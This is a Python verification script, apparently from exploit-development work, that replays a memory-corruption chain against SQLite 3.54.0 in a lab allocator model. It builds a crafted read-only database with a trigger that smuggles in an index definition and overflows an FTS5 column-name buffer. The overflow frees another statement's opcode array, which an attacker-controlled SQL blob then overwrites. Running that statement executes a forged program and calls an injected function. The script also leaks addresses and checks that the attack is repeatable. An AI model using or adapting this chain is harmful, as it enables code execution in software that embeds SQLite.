#!/usr/bin/env python3
"""check.py - full replay for arbwrite-xz (lab only: Linux x86_64, SQLite 3.54.0,
XZone arena model, -DNDEBUG; no iPhone test, directive COM.md d367d03).

Chain checked:
  crafted READONLY db (acolname-lab tuning B) + VACUUM main INTO
  -> trigger p2 (type='index' smuggling) -> public 17ca6256 overflow (57 o)
  -> FTS5 aColName Mem[0] : flags=MEM_Null, szMalloc=2400, zMalloc=victim, db=db1
  -> at rollback/finalize: sqlite3DbNNFreeNN(db1, victim) = free(victim) = XZone free
  -> SQL statement S `SELECT X'<hex2300>' || ''` (prepared before the VACUUM)
     steps after it: OP_Concat allocates 2302 -> 2304 o (class 2560), which is
     exactly the freed block -> attacker bytes written over it
  -> victim = Vdbe.aOp (2400 o block 2560) of statement V prepared before the
     VACUUM; stepping V executes the forged VdbeOp program taken from the blob.

Cases:
  xztest      raw XZone model free() semantics (reuse, double free, interior ptr)
  leak        addresses of V->aOp (victim), sqlite3* db1, probe (deterministic:
              arena mapped at fixed base 0x600000000000, binary -no-pie)
  main        real db pointer, flags=MEM_Null -> free + reuse + forged program
              (variant func: Integer r1..r3; Function p4=ctx; Halt -> arb_probe)
  main2       same run again -> determinism
  nofree      control: payload flags=0 -> no free, S does not land on aOp,
              V runs its original SELECT 1..30 (col0=1), no probe
  fakedb      payload db = zeroed 4096-byte fake sqlite3 (no real db pointer)
  result      same free, forged program Integer 0x777 / ResultRow / Halt ->
              sqlite3_step(V)=SQLITE_ROW, sqlite3_column_int64(V,0)=0x777
  trace       rerun of main with NB_LOG/NB_REPORT: shows the XZone free of the
              victim (op=F) and the SQL reallocation of the same pointer (op=M)
"""
import os
import re
import subprocess
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
ROOT = HERE.parent
sys.path.insert(0, str(HERE))
import mkpayload  # noqa: E402
import mkforge    # noqa: E402

WORK = Path(os.environ.get("WORK", "/tmp/arbwrite-xz/work"))
SIM = WORK / "sim_arb"
SQLITE = str(WORK / "sqlite3_354")
OUT = WORK / "cases"
LOG = ROOT / "logs"
OUT.mkdir(parents=True, exist_ok=True)
LOG.mkdir(parents=True, exist_ok=True)

VS = "SELECT " + ",".join(str(i) for i in range(1, 31))
BLOB_N = mkforge.BLOB_N
TUNING = ["--n480", "92", "--nwarm", "29", "--nftc", "37",
          "--content-before", "33", "--content-after", "1"]
ok = 0
bad = 0


def check(desc, cond, detail=""):
    global ok, bad
    if cond:
        ok += 1
        print(f"  ok   {desc}")
    else:
        bad += 1
        print(f"  FAIL {desc}  {detail}")


def kv(line):
    d = {}
    for m in re.finditer(r"(\w+)=(\S+)", line):
        d[m.group(1)] = m.group(2)
    return d


def find_line(text, prefix):
    for ln in text.splitlines():
        if ln.startswith(prefix):
            return ln
    return ""


def db_path(tag):
    """All crafted db files use a path of the SAME length: the db path is copied
    into the sqlite3/btree structures (strlen+1) at open time, so a different
    path length would shift every later XZone allocation."""
    t12 = (tag + "0" * 12)[:12]
    return OUT / f"d_{t12}.db"


def build_db(tag, pay):
    pf = OUT / f"{tag}.payload.hex"
    pf.write_text(pay.hex() + "\n")
    db = db_path(tag)
    assert len(str(db)) == len(str(db_path('main')))
    r = subprocess.run([sys.executable, str(HERE / "build_acol_db.py"), str(db)] + TUNING
                       + ["--payload-file", str(pf)],
                       env=dict(os.environ, SQLITE=SQLITE), capture_output=True, text=True)
    if r.returncode != 0:
        raise SystemExit(f"build_db {tag} failed: {r.stderr[-400:]}")
    return db


def sim(mode, args, extra_env=None, timeout=300):
    env = dict(os.environ)
    for k in ("ARB_VSQL", "ARB_NS", "NB_LOG", "NB_LOG_ALL", "NB_LOG_MIN", "NB_REPORT", "NB_CHUNK"):
        env.pop(k, None)
    env["ARB_VSQL"] = VS
    if extra_env:
        env.update(extra_env)
    r = subprocess.run([str(SIM), mode] + [str(a) for a in args], env=env,
                       capture_output=True, text=True, timeout=timeout)
    return r.returncode, r.stdout, r.stderr


def save(name, text):
    (OUT / name).write_text(text)


def main():
    # ---------------------------------------------------------------- 1. xztest
    print("== 1. xztest : XZone model free() semantics (raw allocator)")
    rc, out, err = sim("xztest", [])
    save("xztest.out", out)
    save("xztest.err", err)
    d1 = kv(find_line(out, "XZTEST alloc2400"))
    check("alloc(2400) is an XZone record: block=2560 alive=1",
          d1.get("known") == "1" and d1.get("block") == "2560" and d1.get("alive") == "1", str(d1))
    check("after free: record known, alive=0",
          "XZTEST after_free known=1 alive=0" in out)
    check("next same-class alloc returns the SAME pointer (LIFO freelist)",
          "same_after_free=1" in out)
    check("double free: model prints 'bad free' and does not push twice (reuse still same)",
          err.count("bad free") == 2 and "alloc_after_double_free same=1" in out, f"bad={err.count('bad free')}")
    check("interior pointer free -> 'bad free'", err.count("bad free") == 2)

    # ---------------------------------------------------------------- 2. leak
    print("== 2. leak : deterministic addresses (fixed arena base, -no-pie)")
    blob_zero = OUT / "blob_zero.bin"
    blob_zero.write_bytes(b"\x00" * BLOB_N)
    db_shape = build_db("leak_shape", mkpayload.build())
    rc, out, err = sim("leak", [db_shape, blob_zero])
    save("leak.out", out)
    save("leak.err", err)
    linfo = kv(find_line(out, "AOPINFO"))
    le = kv(find_line(out, "LEAK"))
    print("  ", find_line(out, "AOPINFO"))
    print("  ", find_line(out, "LEAK"))
    check("leak rc=0", rc == 0)
    check("V's aOp is in the XZone model: known_in_xzone=1 block=2560 req=2400 alive=1",
          linfo.get("known_in_xzone") == "1" and linfo.get("block") == "2560"
          and linfo.get("req") == "2400" and linfo.get("alive") == "1", str(linfo))
    check("dbAux lookaside sz=1200 (two-size default) and S's own aOp stays in lookaside (nOpAlloc=30)",
          linfo.get("lookaside_sz") == "1200" and le.get("s0_nopalloc") == "30", str(le))
    check("V has 35 ops, aOp grown 25->50 slots (2400 o, class 2560)",
          le.get("v_nop") == "35" and le.get("v_nopalloc") == "60", str(le))
    db_addr = int(le["db"], 16)
    fake_addr = int(le["fake_db"], 16)
    probe = int(le["probe"], 16)
    aop = int(le["v_aop"], 16)
    check("addresses are in the fixed arena 0x600000000000.. (db1, aOp)",
          (db_addr >> 40) == 0x60 and (aop >> 40) == 0x60, f"db={db_addr:#x} aop={aop:#x}")
    check("aOp is a live XZone block of class 2560", linfo.get("block") == "2560" and (le.get("v_aop", "").startswith("0x6000000")))

    # ---------------------------------------------------------------- 3. main
    blobs = {}
    for variant in ("func", "result"):
        b = OUT / f"blob_{variant}.bin"
        b.write_bytes(mkforge.build(aop, probe, BLOB_N, variant))
        blobs[variant] = b

    pay_main = mkpayload.build(flags=0x01, db=db_addr, szmalloc=2400, zmalloc=aop)
    db_main = build_db("main", pay_main)

    def do_attack(tag, db, blob, extra_env=None):
        outdb = OUT / f"{tag}.out.db"
        outdb.unlink(missing_ok=True)
        rc, out, err = sim("attack", [db, outdb, blob], extra_env=extra_env)
        save(f"{tag}.out", out)
        save(f"{tag}.err", err)
        return rc, out, err

    print("== 3. main : corrupted aColName Mem -> free(V->aOp) -> SQL concat realloc -> forged program")
    rc, out, err = do_attack("main", db_main, blobs["func"])
    atk = kv(find_line(out, "ATK"))
    vac = find_line(out, "VACUUM")
    ss = kv(find_line(out, "STEP_S"))
    sv = kv(find_line(out, "STEP_V"))
    end = kv(find_line(out, "ARB_END"))
    head = find_line(out, "AOP_HEAD")
    probe_ln = find_line(err, "NB_ARB_PROBE")
    print("\n".join("   " + x for x in out.splitlines()))
    print("   stderr(NB_ARB_PROBE): " + probe_ln)
    check("attack rc=0", rc == 0)
    check("same addresses in the attack run as in leak (db, v_aop)",
          int(atk.get("db", "0"), 16) == db_addr and int(atk.get("v_aop", "0"), 16) == aop, str(atk))
    check("VACUUM rc=19 err=FTS_SURVIVED (trigger p2 RAISE, normal in this chain)",
          "VACUUM rc=19" in vac and "FTS_SURVIVED" in vac, vac)
    check("S's SQL result buffer (step rc=100, len=2300) IS the freed V->aOp block (match_v_aop=1)",
          ss.get("rc") == "100" and ss.get("len") == "2300" and ss.get("match_v_aop") == "1"
          and int(ss.get("buf", "0"), 16) == aop, str(ss))
    check("forged slot 0 head is Integer 0x4142 (48 00 00 00 42 41 00 00)",
          head.strip() == "AOP_HEAD 48 00 00 00 42 41 00 00", head)
    check("STEP_V rc=101 (SQLITE_DONE), probe_calls=1, args 0x4142/0x4344/0x4546, ctx=aop+0x100",
          sv.get("rc") == "101" and sv.get("probe_calls") == "1" and sv.get("a0") == "0x4142"
          and sv.get("a1") == "0x4344" and sv.get("a2") == "0x4546"
          and int(sv.get("ctx", "0"), 16) == aop + 0x100, str(sv))
    check("NB_ARB_PROBE printed by the forged FuncDef.xSFunc (1 call, 3 args)",
          "call=1" in probe_ln and "a0=0x4142" in probe_ln and "a1=0x4344" in probe_ln
          and "a2=0x4546" in probe_ln, probe_ln)
    check("ARB_END probe_calls=1 match_at=0", end.get("probe_calls") == "1" and end.get("match_at") == "0", str(end))
    check("no XZone 'bad free' during the chain (clean free path)", "bad free" not in err,
          f"count={err.count('bad free')}")
    check("no SIM_FAULT", "SIM_FAULT" not in err)

    # ---------------------------------------------------------------- 4. main2
    print("== 4. main2 : determinism (second fresh run)")
    rc2, out2, err2 = do_attack("main2", db_main, blobs["func"])
    def keys(out):
        # s0_aop lives in the dbAux lookaside buffer (separate mmap, ASLR); the
        # fixed-arena values (db, db_aux, v_aop, ...) must be identical.
        return [re.sub(r" s0_aop=\S+", "", find_line(out, p)) for p in
                ("ATK", "VACUUM", "STEP_S", "AOP_HEAD", "STEP_V", "ARB_END")]
    check("second run rc=0 and identical lines (ATK/VACUUM/STEP_S/AOP_HEAD/STEP_V/ARB_END)",
          rc2 == 0 and keys(out) == keys(out2), "\n".join(keys(out2)))

    # ---------------------------------------------------------------- 5. nofree
    print("== 5. nofree : control payload flags=0 (no MEM_Null free path)")
    pay_nf = mkpayload.build(flags=0, db=db_addr, szmalloc=0, zmalloc=0)
    db_nf = build_db("nofree", pay_nf)
    rc, out, err = do_attack("nofree", db_nf, blobs["func"])
    ss = kv(find_line(out, "STEP_S"))
    sv = kv(find_line(out, "STEP_V"))
    end = kv(find_line(out, "ARB_END"))
    print("\n".join("   " + x for x in out.splitlines()))
    check("nofree: VACUUM rc=19 FTS_SURVIVED", "VACUUM rc=19" in out and "FTS_SURVIVED" in out)
    check("nofree: S's buffer does NOT match V->aOp (match_v_aop=0)",
          ss.get("match_v_aop") == "0" and int(ss.get("buf", "0"), 16) != aop, str(ss))
    check("nofree: V runs its original program: rc=100 col0=1, probe_calls=0",
          sv.get("rc") == "100" and sv.get("col0") == "1" and sv.get("probe_calls") == "0", str(sv))
    check("nofree: no NB_ARB_PROBE, ARB_END probe_calls=0, no bad free",
          "NB_ARB_PROBE" not in err and end.get("probe_calls") == "0" and "bad free" not in err)

    # ---------------------------------------------------------------- 6. fakedb
    print("== 6. fakedb : Mem.db = zeroed 4096-byte buffer (no real sqlite3* needed in the model)")
    pay_fk = mkpayload.build(flags=0x01, db=fake_addr, szmalloc=2400, zmalloc=aop)
    db_fk = build_db("fakedb", pay_fk)
    rc, out, err = do_attack("fakedb", db_fk, blobs["func"])
    ss = kv(find_line(out, "STEP_S"))
    sv = kv(find_line(out, "STEP_V"))
    end = kv(find_line(out, "ARB_END"))
    print("\n".join("   " + x for x in out.splitlines()))
    print("   stderr bad_free=%d probe=%s" % (err.count("bad free"), find_line(err, "NB_ARB_PROBE")))
    check("fakedb: rc=0, no crash", rc == 0 and "SIM_FAULT" not in err)
    check("fakedb: buffer reuse still happens (match_v_aop=1)",
          ss.get("match_v_aop") == "1" and int(ss.get("buf", "0"), 16) == aop, str(ss))
    check("fakedb: forged program runs (probe_calls=1, args 0x4142/0x4344/0x4546)",
          sv.get("probe_calls") == "1" and sv.get("a0") == "0x4142" and sv.get("a1") == "0x4344"
          and sv.get("a2") == "0x4546" and end.get("probe_calls") == "1", str(sv))
    save("fakedb_badfree.txt", "\n".join(l for l in err.splitlines() if "bad free" in l) + "\n")

    # ---------------------------------------------------------------- 7. result
    print("== 7. result : forged program Integer 0x777 / ResultRow / Halt (value read via public API)")
    rc, out, err = do_attack("result", db_main, blobs["result"])
    sv = kv(find_line(out, "STEP_V"))
    end = kv(find_line(out, "ARB_END"))
    head = find_line(out, "AOP_HEAD")
    print("\n".join("   " + x for x in out.splitlines()))
    check("result: rc=0, no bad free, no fault", rc == 0 and "bad free" not in err and "SIM_FAULT" not in err)
    check("result: forged slot 0 head Integer 0x777 (48 00 00 00 77 07 00 00)",
          head.strip() == "AOP_HEAD 48 00 00 00 77 07 00 00", head)
    check("result: sqlite3_step(V) rc=100 (SQLITE_ROW), sqlite3_column_int64(V,0)=0x777 (1911), no probe",
          sv.get("rc") == "100" and sv.get("col0") == "1911" and sv.get("probe_calls") == "0", str(sv))
    check("result: ARB_END probe_calls=0", end.get("probe_calls") == "0")

    # ---------------------------------------------------------------- 8. trace
    print("== 8. trace : XZone log of the free and of the SQL reallocation (NB_LOG=1 NB_LOG_MIN=2000 NB_REPORT=1)")
    rc, out, err = do_attack("trace", db_main, blobs["func"],
                             extra_env={"NB_LOG": "1", "NB_LOG_MIN": "2000", "NB_REPORT": "1"})
    ss = kv(find_line(out, "STEP_S"))
    sv = kv(find_line(out, "STEP_V"))
    pat_f = re.compile(r"XZALLOC seq=\d+ op=F ptr=%s\b.*alive=0" % re.escape(hex(aop)))
    pat_m = re.compile(r"XZALLOC seq=\d+ op=M ptr=%s\b.*req=2304\b.*alive=1" % re.escape(hex(aop)))
    lf = [l for l in err.splitlines() if pat_f.search(l)]
    lm = [l for l in err.splitlines() if pat_m.search(l)]
    ov = [l for l in err.splitlines() if l.startswith("XZOVERFLOW") and "beyond_block=57" in l]
    ar = [l for l in err.splitlines() if l.startswith("XZARENA")]
    for l in lf[:2] + lm[:2] + ov[:1] + ar[:1]:
        print("   " + l[:200])
    check("trace: attack still succeeds (match_v_aop=1, probe_calls=1)",
          ss.get("match_v_aop") == "1" and sv.get("probe_calls") == "1", str(ss))
    check("trace: XZone free op=F on the victim pointer (alive=0) at rollback",
          len(lf) >= 1 and ss.get("match_v_aop") == "1", f"n={len(lf)}")
    check("trace: XZone alloc op=M same pointer req=2304 (SQL OP_Concat output) alive=1",
          len(lm) >= 1, f"n={len(lm)}")
    check("trace: overflow report beyond_block=57", len(ov) >= 1)
    # keep the excerpt in the repo logs
    excerpt = "\n".join(lf[:2] + lm[:2] + ov[:2] + ar[:2]) + "\n"
    (LOG / "trace_main_excerpt.txt").write_text(excerpt)

    # logs kept in the repo (small)
    for name in ("main.out", "nofree.out", "fakedb.out", "result.out"):
        src = OUT / name
        if src.exists():
            lines = [l for l in src.read_text().splitlines() if not l.startswith("XZOVERFLOW")]
            (LOG / name).write_text("\n".join(lines) + "\n")

    print(f"== done: {ok} ok, {bad} FAIL")
    return 0 if bad == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
